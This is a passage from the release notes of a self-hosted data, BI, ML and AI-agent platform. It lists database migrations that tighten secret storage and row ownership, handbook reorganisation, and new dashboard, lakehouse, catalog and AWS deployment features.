  minute cadence as daily, so roll back with the schedule set to hourly or
  slower.

- **Apply migration `20261215000000`** (R561) so a row can point only at
  what its owner may use. It changes what six tables accept from a user's own
  token, not what anyone can read, and clears any pointer already written to
  someone else's row: an MCP app's server, a model's production version or
  feature view; and removes a model version, training job or Slack route put
  under someone else's model or workspace. It prints how many it found. The
  app already follows these pointers only to the right owner's rows without
  it.
- **Apply migration `20261214000000`** (R560) so a sealed value never leaves
  the server. No signed-in or signed-out user can read or write a secret's
  `value`, or the `credentials` of a catalog or knowledge base source, any
  more; every other column keeps exactly the rights it had, and the server is
  unaffected. It adds `kb_sources.holds_credentials`, which the Settings page
  counts by. Until it is applied the app already refuses to open a copied
  value, but the envelopes stay readable by whoever a row is shared with, and
  Settings shows the Knowledge base connectors count as unavailable.
  Section 16 of `docs/security/scripts/schema-audit.sql` checks it; a later
  migration that adds a column to one of these three tables calls
  `public.keep_sealed_column_on_server` again, and a test holds it to that.
  This one narrows what the previous release may do, on purpose: rolled back
  onto this schema, it cannot save a secret's value, add a catalog source with
  keys or re-crawl one ([Rolling back one release](docs/DEPLOYMENT.md#rolling-back-one-release)).
- **Apply migration `20261213000000`** (R556) so the catalog keeps no value
  of a column its data's own rules hide. It adds a trigger on
  `catalog_assets` and on the two lakehouse policy tables, and clears the
  samples and ranges already kept for such columns. Until then the app still
  drops them for columns judged personal or tagged `pii` on its own writes and
  hides them in the panel; columns hidden by a mask rule or a row filter keep
  theirs.
- **Apply migration `20261211000000`** (R551) to record what actually happened
  to online predictions: it adds `ml_outcomes` (the owner reads only), and to
  `ml_evaluations` a `source` (`batch` or `online`) and `window_days`, with
  `prediction_id` now null for an online evaluation (never for a batch one, a
  check holds it). Until then `/api/ml/outcomes` answers 503 naming the
  migration; batch evaluations are unchanged.
- **Apply migration `20261210000000`** (R550) to save the newly editable
  machine-learning settings under Admin → Developer runtime: it adds ten
  nullable columns to `notebook_runtime_settings`, and NULL keeps today's
  behaviour (the environment variable, then the default). Until then those
  fields read their values but a save that changes one is refused; every
  other setting saves as before.
- **Check Admin → Developer runtime once after upgrading** (R550). Each field
  now says where its value comes from. If a value set in `.env` shows as
  "Saved here", an earlier save on that page wrote the old built-in default
  over it: press Reset to put the environment's value back.
- **Apply migration `20261209000000`** (R549) so the hourly live-traffic
  check can keep and alert on missing inputs: it adds `missing` and
  `missing_alerted_at` to `ml_traffic_checks`. Until then a batch run is
  still marked and its owner told; the drift check and its alerts are
  unchanged.
- **Apply migration `20261208000000`** (R548) to keep a daily history of
  live-traffic drift: it adds `ml_traffic_daily` (owner reads only). Until
  then the Drift over time chart draws batch runs alone and says why; the
  hourly check and its alerts are unchanged.
- **Apply migration `20261207000000`** (R545) so the hourly live-traffic check
  can record its verdict and alert. It adds the `ml_traffic_checks` table
  (owner reads only) and an index for reading a model's recent requests.
  Until then the model page still measures live traffic when opened; the
  hourly check records nothing and alerts nobody.
- **Apply migration `20261206000000`** (R544) to let a workflow start when a
  model alerts. It adds three columns to `workflows`, one to `workflow_runs`,
  the `alert` run trigger, and `alert_trigger` to what the workflow audit
  trigger watches. Until then every workflow saves and runs as before, and
  switching the setting on says which migration to apply.
- **Apply migration `20261205000000`** (R542) to save Promote model and
  Deploy model steps: it adds them to the step kinds a run records. Until
  then a workflow with one says the migration is missing when it runs; every
  other step works as before.
- **Apply migration `20261204000000`** (R541) to keep ML pipelines in your
  repository: it adds the table that remembers which file a pipeline is kept
  in. Until then the ML pipelines page lists pipelines as before and says the
  repository could not be read; Integrations → Git repository, BI's Git sync
  and notebook versions need nothing new.
- **Apply migration `20261203000000`** (R540) to connect a Kubeflow Pipelines
  server and add Kubeflow steps to ML pipelines: it adds the `kubeflow`
  connection type and the `kubeflow_run` step kind. Until then saving a
  Kubeflow connection says which migration is missing; ML pipelines without a
  Kubeflow step need nothing new.
- **Apply migration `20261202000000`** (R534) to connect an MLflow server: it
  adds the `mlflow` connection type and the `tracking` columns that record
  what was sent. Until then Integrations → MLflow says the migration is
  missing; export and import of zipped MLflow models (R533) need nothing new.
- **Apply migration `20261201000000`** (R532) before turning on
  `ML_SERVING_BACKEND=kserve`: it records which InferenceService a warm
  endpoint is. Sandbox endpoints, the default, need nothing new and work as
  before.
- **Apply migrations `20261127000000` and `20261128000000`** (R531) for Query
  history; the second keeps every digit of a query's cost. Until then
  the page says so, and queries run and are audited as before (their
  records are not kept).
- **Apply migration `20261126000000`** (R529) for tutorials. Until then
  **Learn** says which migration is missing and shows What's new; every
  other page works as before.
- **Apply migration `20261125000000`** (R528) to connect **Any REST API**.
  Until then saving one says which migration is missing; every other app
  source works as before.
- **Apply migration `20261124000000`** (R526) for a forecast per series:
  it adds the series column a forecasting model may name. Until then a
  forecast is one series, as before.
- **Apply migration `20261123000000`** (R519) for a dataset's owner to see
  who else can read it. Until then the dataset page's Access tab says it
  needs the update; everything else on the page works.
- **Apply migrations `20261121000000` and `20261122000000`** (R515, R516),
  for example with `npx supabase db push --remote`, for favourites and the
  trash. Until then the app says the database is behind and names the
  command, the stars are left out, and deleting from a list page says the
  trash is not set up yet instead of deleting.
- **Apply migrations `20261118000000` and `20261119000000`** (R509, R510),
  for example with `npx supabase db push --remote`, to send reports and
  dashboards on a schedule. Until then the Schedule dialog says which
  migration is missing and nothing else changes. Sending also needs a mail
  transport (`SMTP_HOST` or `RESEND_API_KEY`).
- **Point maps can draw streets** (R501, optional). Set
  `PUBLIC_MAP_TILES_URL` to a tile server's `{z}/{x}/{y}` template and
  `PUBLIC_MAP_TILES_ATTRIBUTION` to the credit it requires. Unset, point maps
  draw on a plain ground and no viewer's browser contacts a third party.
- **Apply migration `20261117000000`** (R500) to add the **Grand Prix Results ·
  Sample** dashboard, for example with `npx supabase db push --remote`. It
  adds the sample and gives each existing account a copy, unless the account
  already has a dashboard of that name. No other sample is re-seeded, so one
  an owner has deleted stays deleted. Nothing else depends on it.
- **Apply migration `20261116000000`** (R492), for example with
  `npx supabase db push --remote`. The app works with or without it, but until
  it runs a grantee can still read the terms of the column mask on their own
  grant through the REST API. A release from before R492 on the new schema
  finds no grant where a grant has a mask and it reads grants with the user's
  own session, which fails closed: a dashboard viewer holding such a grant may
  see fewer rows than their grants allow, never more.
- **Apply migration `20261115000000`** (R491), for example with
  `npx supabase db push --remote`. The app works with or without it, but until
  it runs a grantee can still read the names of a share's masked columns
  through the REST API. A release from before R491 on the new schema leaves a
  share with a mask out of its lists instead of naming its masked columns.
- **`APP_ORIGIN` is gone** (R486). A workflow's Swarm step now calls the app
  on the same origin as every other headless run: `PUBLIC_APP_URL`, then
  `SITE_URL`, then `127.0.0.1` on `PORT` (default 8080). If you set
  `APP_ORIGIN` for workflows, set `PUBLIC_APP_URL` instead.
- **Kubernetes from `deploy/k8s`: re-apply the manifests** (R488). The app now
  runs as the `agentswarms` ServiceAccount, with its token mounted and
  `NODE_EXTRA_CA_CERTS`, `NOTEBOOK_K8S_NAMESPACE` and
  `NOTEBOOK_APP_INTERNAL_URL` set, and both RBAC bindings name that account. A
  registry pull secret belongs on that account now, not `default`. The Helm
  chart was already right.

### Changed

- **The handbook uses the whole window, with a frame of its own.** The docs
  sat in a centred box that left a third of a wide screen empty on either
  side. The page list is now a tinted rail flush left that scrolls on its
  own, the article sits beside it at a reading width, and "On this page" is
  flush right. A dark bar in the app's own chrome carries the logo, the theme
  switch and the way back into the app; under it, a deep teal band says
  which part of the handbook a page belongs to, and on the docs home becomes
  the front door: Start, Build, Analyse and Operate, and the latest changes.
  Task cards each carry their own accent, sections are ruled, and body text
  is darker for long reading. Screenshots are never stretched past the size
  they were taken at, and every one is retaken at 1:1 as a lossless PNG,
  with a new one of the Model tab's sampling settings. The
  bar stays pinned as the page scrolls, and Introduction is no longer
  marked in the page list on every page.
- **The BI Workspace, Knowledge Base, Data Catalog, ETL Pipelines,
  Lakehouse and Semantic Layer guides are split into pages.** BI Workspace, at 2,847 lines the
  longest page in the handbook, opens on a map of its tasks, with the AI
  Analyst, building a dashboard, visuals and design, interactivity and
  insights, sharing and publishing, and paginated reports as pages. The
  Data Catalog overview keeps
  choosing a source, uploading, troubleshooting and use cases; connecting a
  source (every connector's fields, sharing, apps, staying connected), the
  catalog (a dataset's page, agent access) and the SQL workbench (engines,
  query history) each have a page of their own. A link to a connector's old
  address, such as `/docs/data#c-snowflake` in a past assistant answer, opens
  it on its new page. ETL Pipelines keeps when to use one, samples and its
  limits on the overview, with building, running and scheduling,
  delivering, and operating on pages of their own. Lakehouse keeps what it
  is, working in it, scale and use cases, with querying, managing tables,
  security, and sharing and interop as pages. Semantic Layer keeps who uses
  it and when a metric beats plain SQL, with building a model, trust
  checks, a worked example, and sharing and certifying as pages. Knowledge
  Base keeps attaching a collection, fixing a wrong answer and use cases,
  with adding sources, indexing and search, recipes by content, and
  sharing as pages. The Developer workspace
  guide gains what to have in place first and its key terms.

- **The handbook opens on tasks, and the Agent Builder guide covers every
  field.** The docs home starts from what you want to do, shows what is
  new, and lists every guide with its pages. Each guide with pages of its
  own opens on a map of the tasks it covers, grouped by what you are trying
  to do. The Agent Builder pages are now task pages: what to have in place
  first, numbered steps, and every field with whether it is required, its
  default, its limits and an example. Checking them against the app
  corrected:
  - The name, description and system prompt limits (120, 120 and 2,000
    characters), and the Model tab's gateway, Visual BI and Skills
    settings, which were missing.
  - Allowed tables and Allowed MCP servers: left empty, they mean every
    table the owner can read and every connected server, not none.
  - The guardrails guide: topic boundaries apply without Enable input
    filtering and match as text (a restricted "art" also refuses "start");
    the citation and hallucination checks warn rather than replace an
    answer; the four unenforced settings are listed with what to use today;
    and a swarm node runs with its own copy of the agent's guardrails.

- **The handbook's longest guides are split into pages, with screenshots.**
  The Dashboard, Agent Builder, Swarm Canvas and Developer workspace guides
  each open on an overview with a list of the pages in the guide, and each
  part has its own page, the way ML Models already did. The Quickstart,
  Dashboard, Agent Builder, Agent Chat, Skills and Swarm Canvas pages show
  the screens they describe. Checking each page against the app found three
  that said something it does not do:
  - The Quickstart picked a model in Agent Chat, which has no model
    picker. The model is chosen on the agent's Model tab.
  - Agent Chat's "model override" was a fallback: the chat moves to another
    model only after the chosen one fails, and says so in its header.
  - Four guardrails were described as working: max turns, the rate limit,
    approval above a cost, and the custom output filter. They are saved
    but not yet applied, and the page now says so and points to the limits
    that are (Budgets, and a gateway key's rate limit).

  A link to a section that moved still opens it: the assistant's answers in
  past chats link to addresses such as `/docs/dashboard#trash`, which now
  open the Trash page at that section. The docs check fails on a screenshot
  that is missing, the wrong size, or unused.

- **Opening a page no longer downloads every dataset** (R566). The AI
  Analyst, the Data Catalog, the workbench, a dashboard (for its owner), the
  report designer, data prep, Visual BI in chat and document generation each
  read every row of every dataset into the browser before doing anything
  with them. On the test stack, opening the AI Analyst with nothing asked
  read all 50 datasets: 36,894 rows, 13 MB of row JSON, in 104 requests,
  the slowest 2.8 s. The workbench showed its table list only once all of
  it had arrived.
  - Pages now read the dataset list only: names and columns.
  - A query loads the datasets it names, once per page visit, and no
    others. An analyst loads the datasets in its scope when it is asked
    something, starting when the question box is focused.
  - Each page visit reads the rows it queries afresh, as before. Two loads
    of one dataset never run at once.
  - A dataset's row count shows once its rows are loaded, and is left out
    before then rather than shown as 0.
  - Opening an analyst with past analyses no longer asks the model for
    starter questions. They were requested on every open and then hidden
    behind the last analysis, one model call each time.

- **Data science follows the work** (R539). The menu reads in the order a
  model is made, under three named steps:
  - **Develop:** Developer workspace, Feature views, Experiments.
  - **Deploy:** ML Models, Model serving.
  - **Monitor:** ML operations.

  Model serving has a **Deploy a model** button. It lists the production
  versions with no endpoint and the stopped ones, and opens the one picked
  where it is deployed.

- **A calmer look** (R517). Every page opens the same way: where you are, a
  title that matches its name in the menu, one sentence on what the page is
  for, and its own buttons on the right. Titles were in three sizes and two
  typefaces, some with an icon. Cards and buttons are flat with a fine
  border: no coloured glow, no lift on hover, no shadow under the main
  button. The small label above each title is grey, not the accent colour.
  Agent and dashboard cards mark each one with a soft tint instead of a
  bright gradient. Counts on the inbox and the bell use the accent, not red,
  and the approvals count stops at 99+. The note about an unsaved session is
  one slim grey line ("You were on Dashboard 7 hours ago. Go back there")
  instead of a coloured bar with two buttons that did the same thing. In
  Agent Chat the agent's mark is a soft tint, the send button is the plain
  main button, and the conversation sits on the page colour with no glow
  behind it. On a running swarm the step at work has an amber edge and a
  pulsing dot; the card no longer pulses, glows and grows, so its name stays
  readable. Messages say what happened without exclamation marks or
  "successfully" ("Password changed"). Pages
  renamed to match the menu: Integration Hub → Integrations, Budgets &
  Guardrails → AI Budgets, MCP Integrations → MCP Servers, Knowledge Bases →
  Knowledge Base, Swarm Observability → Swarm Traces, Swarms → Agent Swarms,
  Prompt Comparison Lab → Prompt Compare, Identity & Access Management → IAM,
  Account Settings → Account.
- **Deleting moves things to the trash** (R516). See Added.
- **Model Registry is now AI Model Catalog** (R514), under Integrations. It
  lists the models other people host; the models you train are under Data
  science → ML Models. Search still finds it by its old name, and its address
  is unchanged.
- **Monitoring moved to Admin** (R514), beside IAM and Developer runtime. It
  was listed under Observability for everyone, and only a superadmin can use
  it.
- **Each page takes the group above its title from the menu** (R514). The
  Knowledge Base page named a group it was no longer in.
- **Budgets and keys say where the rest is** (R514). The AI Budgets page says
  that a group's ceiling and a key's cap also apply and where each is set, and
  the group budgets tab links back. Admin → IAM remembers its tab in the
  address, so Admin → IAM → Budgets can be linked to. The Secrets page links to
  the list of every key under Settings → API Keys.
- **A point map without streets tells its owner how to add them** (R504).
  With no tile server set, a point map draws its points on a plain grid, and
  an owner who saw only dots took the map for broken. The dashboard's owner
  now sees _No street map: how to add one_ in the map's corner, linking to the
  BI docs; readers of a shared link or an embed see nothing new. The install
  guide's troubleshooting covers it too.
- **Map tiles send the site's address as their Referer** (R504). Tiles were
  requested with no Referer, which tile servers' terms expect from a browser
  (OpenStreetMap's do). They now send the site's origin only, never the page's
  path, so no dashboard id or share link reaches the tile server. The docs no
  longer say OpenStreetMap's servers refuse applications: they allow light use
  with their credit shown, and block heavy use.
- **Key fields are a list of your secrets, not a box to paste into** (R493).
  Wherever the server already resolves `{{secret:NAME}}`, the field is now a
  searchable list of the secrets you may use there, with **New secret…** to
  store one (encrypted) without leaving the form: swarm HTTP node headers (each
  row is Text or Secret, with an optional Bearer/Basic/Token scheme) and the
  A2A node's auth token, workflow HTTP headers, the ETL stream and reverse-ETL
  secret pickers and pipeline secret bindings (now rows of variable and
  secret), the MCP builder's bindings, the lakehouse Iceberg catalog's token and
  OAuth2 secrets, the Data Catalog wizard's Glue, Iceberg REST and bucket keys,
  warehouse connection keys and passwords, the gateway, Firecrawl and n8n keys,
  notification webhook URLs, and the API key of each LLM provider kept in
  Integrations. A shared secret shows whose it is and where its owner lets it
  go, and is flagged when the field sends it to a host its owner has not
  allowed; fields that take only your own secrets (a run's environment, a
  webhook URL) list only those, and say that shared ones are left out. Picking a
  secret for a binding with no variable name yet names it after the secret, and
  a header value typed as `{{secret:NAME}}` turns into a Secret row, where a
  missing secret shows as not found. A key saved before shows as "A key is saved here
  directly — replace it with a secret", is never displayed, and keeps working
  until a secret is picked; a secret that no longer exists shows as not found.
  The Test buttons on the Integrations page now resolve a picked secret the way
  the run does (the same host rules), and n8n's and an LLM provider's Test
  re-use the saved key when the field is left as it is. An ETL pipeline's save now refuses a secret
  binding the run would skip (it used to drop the line without a word), so a
  pipeline holding such a line must have it fixed or removed before it saves.
  The swarm templater now leaves exactly the references the server resolves
  (it skipped `{{Secret :x}}` too, which the server then sent as text). R494
  takes the list to the fields whose server did not resolve secrets yet.
- **The rest of the key fields are a list of your secrets too** (R494). The
  server now resolves `{{secret:NAME}}` in, and the form offers a list for:
  agent and swarm web-tool keys (Brave, Tavily, SerpAPI, Firecrawl with its
  own key, ScrapingBee), which were kept in plain text on the agent and on
  every swarm node; the MCP server token; the Git access token for BI export
  and notebook commits; the Slack signing secret and bot token and the Teams
  client secret; every knowledge-base connector credential; every app source
  credential (Stripe, HubSpot, Salesforce, Jira and the other thirteen); and
  the credentials of Bedrock, Vertex, Azure OpenAI, OCI and Claude Platform on
  AWS. Each resolves for the owner of what it belongs to, toward the hosts
  that call reaches (a provider's API, the instance or site a source names, the
  endpoint an LLM credential uses), so a secret shared with the owner works
  where its owner allowed those hosts. A web-tool key is the exception: it
  resolves for whoever runs the agent, so a colleague using a shared agent needs
  that secret shared with them (before, anyone who could read the agent read
  the key). A Slack signing secret is never sent anywhere, so it takes only a
  secret you own, and a new Slack workspace cannot be connected without one. A
  credential typed in before keeps working and shows as a key saved in the
  field. A reference that cannot resolve is reported where it is used — an MCP
  call or probe, a sync, an export — rather than calling without the
  credential. Editing a knowledge-base source now keeps the credentials you
  leave as they are, as the form says; changing one used to drop the others (an
  email beside a token), and a field with nothing stored no longer reads
  "(stored)".
- **Variables are picked, not typed** (R495). In a swarm node, every field that
  takes `{{name}}` — the system prompt (agent, loop and For Each), a Retrieve
  query, the HTTP URL, body and text headers, a Tool argument, a Set Variable
  value — has a **Variable** menu that lists what the node can read when it
  runs: the run's input and start-form fields, then the outputs of the steps
  leading into it, nearest first, with an approval's `_approved` flag, Set
  Variable keys and Extract fields. A step that runs later or on another branch
  is not offered, since it has set nothing yet. The pick goes in at the cursor.
  The fields that name a variable rather than template one are now choices too:
  a node's Inputs (a comma-separated list, where a typo read nothing) and a For
  Each's array source, with "Another name…" for state an API caller seeds. A Tool
  node's MCP server and tool are picked from the connected servers and the tools
  each listed. A report's header and footer slots have a **Token** menu
  (`{{page}}`, `{{pages}}`, `{{title}}`, `{{date}}`, `{{time}}`), and a workflow
  header set to Text has the **Parameter** menu its URL and body already had.
  The swarm docs said `{{input}}` is the value on the incoming edge; it is what
  the run was started with (a loop's prompt is the exception), and now says so.
  Two bugs found while testing it: a pick made before clicking into the field
  went to the START of its text (a field nobody has clicked reports its cursor
  at 0; it now goes at the end), which the workflow editor's Parameter button
  had always done; and a popover that first appeared while a dialog was open —
  a workflow's Parameter menu, as a parameter is added in Settings — opened
  into nothing once that dialog closed. Every popover now lets go of a dialog
  that has left the page.
- **Data references are picked too** (R496). In an ETL pipeline, the four node
  fields that read a run parameter — a storage source's path, an HTTP source's
  URL, a filter's condition and a SQL step's query — list the pipeline's
  default parameters and any name its nodes already read, and say the format
  (`{{params.name}}`, or `{{params.name|fallback}}`) and where the value comes
  from. The UI never mentioned these before. The filter, SQL and derive fields
  also list the upstream columns, spelled so a name like `Unit Price` works.
  **Run with parameters** opens on the names the nodes read, not on an
  example whose names nothing read. A storage source whose crawl found nothing
  now shows its saved path instead of an empty folder list. In the semantic
  layer, each dimension's and metric's SQL has an **Insert** menu: the source's
  columns, the declared `{{parameters}}`, and in a derived formula the other
  `{metrics}`. An IAM share's row filter has an **Attribute** menu listing every
  key set on the Attributes tab, added as its own `{{user.key}}` value — a
  misspelt key was a grant that refused every query its grantees made.
- **Sheets: resizing a selection resizes all of it** (R497). With the whole
  sheet selected (Select All or Ctrl+A) or whole columns or rows selected by
  their headers, dragging a header's edge changed only that one column or row;
  it now resizes every selected one, as Excel and Google Sheets do, and a
  double-click on the edge fits every selected column. A block of cells still
  resizes only the dragged column. The header menus gain **Fit column width to
  data** and **Fit row height to data**; fitting leaves an empty column's width
  as it was instead of shrinking it to a sliver. **Ctrl+Space** selects whole
  columns, **Shift+Space** whole rows (it used to type a space into the cell)
  and **Ctrl+Shift+Space** the sheet. A whole-column selection stays whole as
  the grid grows while you scroll.
- **BI: KPIs that compare periods, narratives, and styled table cells**
  (R498). A KPI given a date shows the latest period, its change against the
  period before or the same period last year, a trend line and progress
  toward a target; a missing comparison period is said, not replaced by an
  older one. The new **Narrative** visual computes a sentence from its rows —
  top or bottom N, period over period, forecast, anomaly, growth rate, top
  movers — and follows the dashboard's filters; an author can write their own
  sentence with values picked from a menu. Table columns gain data bars,
  pictures and links (http(s) only), colour rules on text as well as numbers,
  rule icons and whole-row highlights. **Generate Entire Dashboard** now plans
  period KPIs and narratives, shaped from the columns each query returned;
  the e-mailed digest, the change log and the PowerPoint export read a period
  KPI's latest value.
- **BI: build a visual from fields** (R499). The builder opens in **Fields**
  mode: pick a table, click fields into Group by and Values, and it writes the
  aggregating query — sums, averages, distinct counts, date periods (text
  dates such as 11/9/2024 included), filters, top N or the latest N periods,
  calculated fields — runs it over the whole table, picks the chart and names
  it. Picking a table used to write `SELECT * … LIMIT 50`, so a chart summed
  fifty arbitrary rows. **Edit as SQL** carries the written query into SQL
  mode. Bar, line, area and radar charts draw several values at once, named
  in words in the legend; a radar takes them as spokes, each on its own scale
  so sales in millions and quantity in units read on one chart. The table to
  build from is searched, not scrolled for. Table columns can be retitled and
  the totals row turned off; the preview suggests the narratives its rows
  support.
- **BI: dashboards designed for their subject, and a Grand Prix sample**
  (R500). A dashboard's canvas can be **Always dark** for every viewer, take
  any colour and a faint Grid, Fine grid or Diagonal pattern. A widget can sit
  on the canvas with **No card**, hide its title, and set its title's size and
  colour and its accent from any colour. Text blocks take a size, alignment,
  colours and italic, and keep typed line breaks. Four visuals are new (31 in
  all):
  - **Cards** from templates (`{{column}}`, `{{column|ordinal}}`, `**bold**`),
    as a podium or a list, with pictures.
  - **Rank over time**, drawn from only the rows where a rank changes.
  - **Start → finish**.
  - **Radial bars**.

  Lines, rank charts and radial bars take each series' colour from a
  `#rrggbb` column, and lines can name every line at its end. Lines also get
  shaded spans. Tables get Gold/Silver/Bronze rules, text before and after a
  value, and shaded alternate rows. Heatmaps get a green/red scale either
  side of zero. The **Grand Prix Results · Sample** dashboard was built with
  all of this in the editor: the 2026 Brazilian Grand Prix and the
  championships after it. Its data comes from the public Jolpica F1 API, and
  `scripts/buildGrandPrixSample.mjs` rebuilds it for any race.

### Added

- **AWS for small teams: one machine, and a smaller highly available size**
  (R622). The smallest AWS install was the `dev` size, at $260 to $400 a
  month and not highly available.
  - **One machine** (`deploy/aws/terraform/tiny`, about $115 a month). One
    `t4g.xlarge` runs the install `setup-selfhosted.sh` gives a single VM, from
    the release's published images, with Caddy in front for HTTPS (your domain
    through Let's Encrypt, or CloudFront's name). Everything lives on a separate
    data disk, Docker's data root included, snapshotted daily; a restore is a
    new install from a snapshot (`data_snapshot_id`). Changing `release` or
    `app_env` and applying runs the installer again through Session Manager,
    after a snapshot. No SSH; containers cannot use the machine's role.
  - **`xsmall`, highly available** (about $235 on ECS, $255 on VMs, $260 on
    EKS). Two of everything in two AZs and a Multi-AZ database, as `small`,
    but on `t4g` machines, a `db.t4g.micro` database, and a self-replacing NAT
    instance per AZ instead of a NAT gateway (`nat = "instance"` in
    `modules/network`, about $7 an AZ against $33). On EKS the chart's requests
    come down to fit and the sandbox pool starts from none.
  - **Smaller knobs on every root**: `nat`, `db_instance_class`, and a size's
    own app settings (`app_env` in `sizes.json`) and helper sizes.
  - Tests check that every size's ECS services fit its hosts, that docgen and
    js-sandbox sizes are ones Fargate runs, and that the HA sizes keep two of
    everything and endpoints in every AZ. The AWS Emulator rehearsal takes
    `tiny` and a `SIZE`: `ecs` at `xsmall` applied 178 resources and `tiny`
    18, and it found Data Lifecycle Manager refusing a colon in the snapshot
    policy's description.
  - The AWS page (and `docs/deploy/AWS.md`) has the new sizes, a section on
    the smallest HA size, and one on one machine: deploying it, what it gives
    up, backups and restoring, upgrades. The Self-hosting overview and
    `DEPLOYMENT.md` point to both sizes.
- **Where a setting goes** (Self-hosting → Configuration). One table names the
  file or Terraform variable that takes a setting for each way of running the
  platform (Compose, `npm run dev`, and the AWS `tiny`, `ecs`, `vm` and `eks`
  roots) and what makes it take effect, with a warning that `app_env` ends up
  in Terraform state and so is no place for a secret.
- **Tutorial: build a tool server for an agent** (MCP guide). Deploy the Hello
  world server, call a tool by hand, register it for your agents, and watch an
  agent call it warm and from cold, run end to end on a real install: the
  first deploy timing out on a busy machine, and the model counting nine
  words itself until it was told to use the tool. The docs home lists twelve
  tutorials.
- **An analyst's answer reads the lake at one moment** (R581). An AI Analyst
  answer runs up to four queries, three at a time, then a self-check that may
  correct some. Over the lakehouse each read the table as it was when its own
  query ran, so a total and the breakdown beside it could disagree in one
  answer while rows landed.
  - **On the page.** The first query of an answer asks for the moment; the
    steps running beside it wait for the pin it brings back (dashboards hand
    a pin along a loop, one query at a time, which side-by-side steps would
    miss). The self-check's corrections and governed steps over the lakehouse
    read it too.
  - **Embedded, and in channels.** One moment per answer on the server.
  - **Scheduled runs and Run now.** One moment per run, so what moved since
    last time compares two moments rather than a mixture.
  - **Still read as they are:** other databases, and one edited step re-run
    on its own.

- **Reports and governed metrics read the lake at one moment** (R579).
  R578 held a dashboard's widgets to one snapshot; reports and metric
  widgets still read the lake query by query.
  - **Reports.** A scheduled report, its Send now and its preview read every
    block over the lakehouse at one snapshot, and so does **Run report** in
    the designer (and the run an export does first). A total on page one and
    the rows behind it on page three agree while rows keep landing.
  - **Run report without parameters.** The button was shown only beside
    parameters, so a report without any could run its blocks only one by
    one, and its PDF printed rows from whenever each had last run. It now
    has the bar too, with just Run report.
  - **Governed metrics.** A metric widget over the lakehouse reads the moment
    of the dashboard refresh it is part of, on a schedule and from the
    toolbar. Its record names that moment with the rest.
  - **Still read as they are:** other databases, a single block or widget
    refreshed on its own, and a shared view's Direct query.

- **A dashboard refresh reads the lake at one moment** (R578). Before, each
  widget over lakehouse tables read them as they were when its own query ran.
  With rows landing all the time, a row count and a breakdown of the same
  rows on one dashboard could disagree, one counting rows the other had not
  seen.
  - **One snapshot per refresh.** Every lakehouse widget reads the snapshot
    that was current when the first of them asked. This holds for a
    schedule, an e-mailed dashboard and the toolbar's Refresh. Alerts checked
    after a scheduled refresh read it too.
  - **The record matches.** The refresh's record names the snapshot its
    widgets read, not one read beside them, so a replay reads what the
    refresh read.
  - **The editor's Refresh.** It runs from the browser, which hands back a
    pin the server signed for that person. The pin stands for half an hour,
    so a browser can read only a recent moment chosen for it. An older
    snapshot still holds rows deleted since, which is why it can't ask for
    any it likes.
  - **What reads as it is.** Other databases keep no snapshots and are read
    widget by widget, as before. A query that names the lake's catalog
    (`lake.sales.orders`) is read as it is; a replay of one is refused
    instead of comparing today's rows with the record.

- **Combine each measure its own way** (R577). A chart that draws several
  measures, such as a combo's bars and line or more values beside the first,
  has a **Combine rows** menu for each. Before, one choice covered them all:
  a combo of hires as bars beside headcount as a line could not average the
  headcount without averaging the hires too, so Engineering's 31 hires over
  eighteen months read 1.72.
  - **Which choice wins.** A measure's own choice outranks the chart's, which
    outranks Automatic. "Aggregate in SQL" pushes each measure down with its
    own aggregate.
  - **Changing the visual.** A chart turned into one that draws a single
    measure keeps the choice that measure had.

- **Dashboards keep up with their data** (R576). Before, an open dashboard
  showed what it loaded until someone reloaded the page, and hourly was the
  most often a schedule could refresh it.
  - **Refresh every 5, 15 or 30 minutes.** Schedule & alerts offers them
    beside hourly, daily and weekly. Each run refreshes the data on the
    server and checks alerts. A run every few minutes sends no "what
    changed" note or e-mailed report; those come with the slower schedules.
  - **Open views pick up new data.** The editor, a viewer, a shared link and
    an embedded dashboard ask when the data last changed as they open, then
    once a minute while on screen. They take the new rows when it has,
    without a reload. Filters, the page, drills and unsaved edits stay as
    they are. A hidden tab asks again when it comes back. A shared link's or
    an embed's reload does not count as another view, and an embed's checks
    have their own rate limit, so embeds left open never use up the first
    loads of new visitors.
  - **Says when it stops.** If a shared link is switched off, or an embed's
    key is disabled or expires, while the view is open, the view keeps what
    it shows and says it is no longer updating, and why. It stops asking, so
    a screen left open does not log a refused embed every minute.
  - **How old the data is, as it ages.** The editor's toolbar now shows "Data
    as of 3m ago · every 5 min", as shared links do, with the next refresh
    in its tooltip. Each widget's age label moves too: "just now" no longer
    stays on a card for an hour.
  - **Refresh one widget** from its menu, as well as the whole page from the
    toolbar.

- **Choose how a chart combines rows** (R575). Charts, KPI tiles and the
  visuals below have a **Combine rows** setting in the builder: Add up,
  Average, Lowest, Highest or Latest date. **Automatic**, the default, reads
  the column as R574 does and names what it chose ("Automatic · average").
  - **Why.** Automatic cannot see an average that nothing marks as one. For
    example, a file of regional averages uploaded as `Mortality` and charted
    with a plain `SELECT` was still added up: Africa read 153.0 for three
    years that average 51.0.
  - **What it overrides.** The setting outranks the query, the name and the
    values. "Aggregate in SQL" and the e-mailed digest's KPI figures follow
    it.
  - **Where it is not offered.** A Pareto chart and a pictogram keep adding
    up, because both show parts of a whole.

- **The catalog follows the personal-data rules when they change** (R559).
  The catalog stores what each column holds, and kept the verdict of the
  rules it was crawled under. A lake file that had not changed was never read
  again, so R558's rules never reached it, and a source crawled only by hand
  kept every old verdict: a users table's `password_hash` stayed unmarked,
  with one hash kept as its sample for everyone the source is shared with.
  The rules now carry a version, and each verdict records the one that made
  it. Without anyone crawling, a background pass judges every stored column
  again as far as that is possible without reading the data: a column judged
  by its name gets the name's current verdict, and one judged from its values
  gains what its name now says where those values could not have said
  otherwise, losing nothing. A newly marked column drops the value the catalog
  kept of it. The next crawl then reads an unchanged file judged under older
  rules once more. Also fixed: a file read again only to count or judge it,
  whose read failed, was listed with no columns; it keeps what was known.
  A test now fails if what any column is judged to hold changes while the
  version stays the same.
- **Password columns found by name, and names that only point at personal
  data left alone** (R558). Held to every column of 24 tables from public
  sample databases and two common sign-in schemas (253 columns), the name
  check got 35 wrong. It never found a
  password or token column (`password`, `PasswordHash`,
  `encrypted_password`, `recovery_token`), so the catalog kept one hash as
  the column's sample and a quality finding could quote them. It marked
  columns that only point at, time or describe personal data (`address_id`,
  `CreditCardID`, `email_confirmed_at`, `phone_type`), which put them to
  owners as columns to hide from shares and, since R557, stopped an
  accepted-values check on `phone_type` showing its examples. And it called
  `c_birth_country` "dates of birth". Now passwords and keys are found by
  name, a name whose last word is a key, a time or a description is not
  taken for the data (keys that encode it, such as `birth_date_sk` or
